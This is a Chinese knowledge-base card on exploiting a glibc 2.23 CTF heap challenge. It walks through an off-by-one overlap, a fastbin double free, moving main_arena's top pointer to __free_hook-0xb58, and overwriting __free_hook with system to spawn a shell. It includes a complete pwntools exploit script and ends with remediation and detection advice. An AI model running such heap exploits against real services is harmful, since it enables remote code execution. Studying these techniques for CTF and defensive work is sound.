---
id: binary-pwn-heap-glibc223-top-relocate-freehook-system
title: glibc 2.23 fastbin dup 改 main_arena top 指针：把 top 迁到 __free_hook-0xb58，连续分配覆盖 __free_hook=system
type: scenario
domain: binary
path: binary/pwn/heap
technique: fastbin-dup-mainarena-top-relocate-freehook-system
tags:
- pwn
- heap
- glibc-2.23
- fastbin-dup
- off-by-one
- top-chunk
- free-hook
- main-arena
- one-gadget
- system
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1229
  verified_at: '2026-12-14T07:44:25+08:00'
  notes: 已对照原文与全部11张图片核对；libc泄露(main_arena+88)、off-by-one改size 0xe1重叠、fastbin double free 3→4→3、main_arena+16伪chunk与main_arena+48指向(图06)、top改到__free_hook-0xb58(图08)、18次0xa0分配后写__free_hook=system(图09)、本地与远程getshell(图10/11)均一致；PoC与原文exp等价；删除一处不当泛称表述；无flag内容
url: /docs/binary/pwn/heap/binary-pwn-heap-glibc223-top-relocate-freehook-system/
draft: false
kb_aliases:
- top chunk 覆写 __free_hook
- top chunk 迁移
- main_arena top 指针改写
- __free_hook-0xb58
- fastbin dup 打 free_hook
- off-by-one 尺寸扩展 double free
- malloc_hook 被保护时打 free_hook
---

## 一句话结论

在 glibc 2.23 的菜单堆题里，当程序每次 malloc 都把 `__malloc_hook` 强制改回安全值、one_gadget 约束又都不满足时，可以先用 off-by-one 扩大 chunk size 制造 overlapping 并构造 fastbin double free，再用 fastbin dup 在 main_arena 内伪造 chunk 并改写 top 指针（原文标注 main_arena+88）到 `__free_hook-0xb58`，随后连续从新 top 分配 0xa0 大小的块直到覆盖 `__free_hook` 写入 `system`，最后 free 一个内容为 `/bin/sh` 的块触发 `system("/bin/sh")` 拿 shell。

## 原理

- **程序侧限制**：保护全开（Full RELRO/PIE/Canary/NX）；`add` 先 `malloc(size)` 再 `read(0, buf, size+1)`，多读 1 字节形成 off-by-one；`delete` 后把指针清零；`show` 打印所有有效指针内容。更关键的是每次 `add` 前都会执行 `replace_hook`：把 `__malloc_hook` 改写为程序初始化时备份的 BSS 值，因此经典的 `__malloc_hook` 劫持即使写入也不生效。
- **libc 泄露**：先分配一个 unsorted bin 大小的 chunk 并 free，再分配同尺寸 chunk 只写 8 字节，被释放 chunk 残留的 fd/bk（`main_arena+88`）随 `show` 输出，得到 libc 基址（libc 2.23 中该偏移为 `0x3c4b20+88`）。
- **off-by-one 制造 overlap 与 double free**：三个 0x68 chunk（记 2/3/4）；free 1 后重新 add 0x68 并写满 0x68 字节再补一字节 `\xe1`，覆盖相邻 chunk2 的 size 低字节（0x71→0xe1）；此时 free(2) 会把扩大后的 chunk 连同 chunk3 一起释放（overlapping）。再分配两个 0x68 分别落回 chunk2 与 chunk3 位置，然后依次 free 落在 chunk3 的块、chunk4、以及仍指向原 chunk3 的索引 3，使 fastbin 0x70 链出现 `chunk3→chunk4→chunk3` 的 double free。
- **fastbin dup 在 main_arena 内伪造 chunk**：链为 `3→4→3`，依次分配：第一次分配写 `fd = __malloc_hook-0x3`（该地址附近存在满足 0x70 fastbin 的 size 值 0x7f）；第二次分配写 `/bin/sh\x00` 备用；第三次分配再写任意值后，下一次 malloc 即落到 `__malloc_hook` 附近的伪块，其用户数据位于 `__malloc_hook+0xd`，从这里写入 0x13 字节填充 + 伪 chunk 头（`p64(0)+p64(0x70)*3+p64(__malloc_hook+0x20)`），在 `__malloc_hook+0x20`（即 main_arena+16）处构造出 size 0x70、fd 指向自身的伪 chunk。
- **改写 top 指针**：下一次 `add(0x68, ...)` 从 main_arena+16 的伪 chunk 分配，用户数据落在 main_arena 内部，写 `0x38` 字节填充后把 top 指针（原文标注 main_arena+88）改为 `__free_hook-0xb58`；该地址上方存在一个足够大的数值（原文截图标注 top chunk size），使后续 malloc 把这里当作合法的 top chunk 继续切分。
- **覆盖 __free_hook**：从新 top 连续分配 0x90（chunk 0xa0）：`0xb58 / 0xa0 = 18` 余 `0x18`，18 次分配后第 19 次的用户数据落在 `__free_hook-8`，写 `8` 字节填充 + `p64(system)` 即把 `__free_hook` 改为 `system`。最后 `free` 内容为 `/bin/sh\x00` 的 chunk（索引 4），glibc 调用 `__free_hook(ptr)` → `system("/bin/sh")` 拿 shell。
- **为什么绕不开 malloc_hook 也成立**：`__malloc_hook` 被程序逻辑持续复原，而 `__free_hook` 未被保护；通过 top 指针改写获得对 libc 数据区的连续分配能力，等于把"任意写"转成"从 top 顺序切块"，无需再依赖 hook 触发 malloc。

## 触发条件

- glibc 2.23（Ubuntu 16.04 默认；`__free_hook`/`__malloc_hook` 仍存在且未启用 safe-linking/top size 新检查）。
- 程序提供 add/delete/show，`add` 存在 off-by-one（`read` 长度比申请大 1）且 `delete` 清零指针，`show` 能输出残留数据。
- `__malloc_hook` 被程序自身逻辑保护（每次分配复原），或 one_gadget 约束无法满足，迫使改打 `__free_hook`。
- 有可用的 fastbin double free（overlapping 构造）与能写入 `/bin/sh` 的堆块。

## 利用步骤

1. 泄露 libc：`add(0x100)`、`add(0x68)`、`delete(0)`、`add(0x100, 'a'*8)`、`show()`，从残留字节读 `main_arena+88`，`libc.address = leak - 0x3c4b20 - 88`。
2. 用 off-by-one 制造 overlap：`add(0x68)`×3，`delete(1)`，`add(0x68, '1'*0x68+'\xe1')` 覆盖 chunk2 size，`delete(2)` 连带释放 chunk3；重新分配两个 0x68 落回 chunk2/chunk3。
3. 构造 double free：free 落在 chunk3 的块、free chunk4、再 free 索引 3（原 chunk3 位置），fastbin 链变为 `3→4→3`。
4. fastbin dup 写 fd：依次 `add(0x68, p64(__malloc_hook-0x3))`、`add(0x68, '/bin/sh\x00')`、`add(0x68, 'cccc')`，再 `add(0x68, 填充+伪 chunk 头)` 在 `main_arena+16` 伪造 size 0x70 的 chunk。
5. 改写 top：`add(0x68, '\x00'*0x38 + p64(__free_hook-0xb58))`，把 top 指针迁到 `__free_hook-0xb58`。
6. 覆盖 `__free_hook`：循环 18 次 `add(0x90, 'aaa')`，再 `add(0x90, 'a'*8 + p64(system))`。
7. `delete(4)`（内容 `/bin/sh`）触发 `system("/bin/sh")`，进入交互拿 flag。

## PoC

```python
from pwn import *

p = process('./heap')
libc = ELF('./heap').libc

def add(size, data):
    p.sendlineafter('Choice :', '1')
    p.sendlineafter('size: ', str(size))
    p.sendafter('data: ', data)

def delete(index):
    p.sendlineafter('Choice :', '2')
    p.sendlineafter('delete: ', str(index))

def show():
    p.sendlineafter('Choice :', '3')

# libc leak
add(0x100, '0000'); add(0x68, '1111'); delete(0)
add(0x100, 'a' * 8); show()
libc.address = u64(p.recvuntil('\x7f')[-6:].ljust(8, '\0')) - 0x3c4b20 - 88

# off-by-one overlap -> double free
add(0x68, '2222'); add(0x68, '3333'); add(0x68, '4444')
delete(1)
add(0x68, '1' * 0x68 + '\xe1')   # chunk2 size -> 0xe1
delete(2)                        # free chunk2 + chunk3
add(0x68, '2222')                # heap2
add(0x68, '5555')                # heap3
delete(5); delete(4); delete(3)  # fastbin: 3 -> 4 -> 3

# fastbin dup: fake chunk in main_arena, relocate top
add(0x68, p64(libc.sym['__malloc_hook'] - 0x3))
add(0x68, '/bin/sh\x00')
add(0x68, 'cccc')
add(0x68, b'\x00' * (0x1b - 8) + p64(0) + p64(0x70) * 3 + p64(libc.sym['__malloc_hook'] + 0x20))
add(0x68, b'\x00' * 0x38 + p64(libc.sym['__free_hook'] - 0xb58))

# carve from new top until __free_hook, write system
for _ in range(18):
    add(0x90, 'aaa')
add(0x90, b'a' * 8 + p64(libc.sym['system']))

delete(4)   # free('/bin/sh') -> system('/bin/sh')
p.interactive()
```

说明：`__free_hook-0xb58` 处需存在满足 top 条件的较大 size 值（原文调试确认）；分配次数按 `0xb58/0xa0` 计算，偏移随 libc 版本调整。

## 变体与关联

- **变体（目标 hook）**：若 `__malloc_hook` 未被保护，可直接把 top 迁到 `__malloc_hook` 上方分配覆盖，或走经典 `__malloc_hook-0x23` fastbin 伪块；本卡针对 malloc_hook 被复原、只能打 `__free_hook` 的场景。
- **变体（版本）**：glibc 2.29+ 增加 top size 校验，需把 top 改到通过检查的偏移（如 `__malloc_hook-0x24`）；2.34 起 hook 被移除，需改打 FSOP/IO 链。
- 关联：[[binary-pwn-heap-fastbin-dup-mainarena-top-hook-0x24]]（glibc 2.30 两轮 dup 改 top 打 malloc_hook，同"改 top 指针"原语不同目标/版本）、[[binary-pwn-heap-glibc223-offbyone-size-extend-overlap-metadata-ptr-freehook]]（2.23 off-by-one overlap 后经元数据指针打 free_hook）、[[binary-pwn-heap-copy-paste-single-side-inuse-uaf-tcache-poison-freehook]]（free_hook=system 的另一种到达方式）。
- 边界：libc 版本决定 `main_arena`/`__free_hook` 偏移与 top 检查行为；程序若不提供 show/残留输出，libc 泄露需另找途径。

## 检测与防御

- **代码修复**：`read(0, buf, size+1)` 改为 `read(0, buf, size)`，消除 off-by-one；free 后清零指针、增加分配索引边界检查，阻断 overlapping 与 double free 构造。
- **运行环境**：使用较新 glibc（2.34+ 移除 `__malloc_hook`/`__free_hook`，2.29+ 的 top size 检查与 2.32+ 的 safe-linking 提高利用难度）；编译期启用 Full RELRO/Canary/PIE 只能提高门槛，不能修复堆逻辑缺陷。
- **检测思路**：对堆题/服务端二进制，监控异常的 `malloc`/`free` 序列（同地址重复 free、超大 size 请求）与崩溃日志中的 `malloc(): memory corruption`、`free(): invalid pointer` 等特征，可用于发现利用尝试。
- **复现注意**：该链依赖具体 libc 版本与偏移，复现前先确认 `libc-2.23`；远程利用需泄露真实 libc 基址后再计算 hook/top 偏移。
